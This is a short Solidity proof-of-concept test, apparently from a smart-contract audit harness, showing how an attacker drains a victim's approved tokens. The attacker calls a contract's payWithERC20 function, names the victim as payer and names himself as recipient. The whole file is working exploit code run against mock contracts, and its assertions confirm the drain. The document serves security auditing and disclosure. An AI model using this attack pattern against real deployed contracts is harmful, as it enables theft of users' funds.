// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 1000e18, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not gain");
    }
}
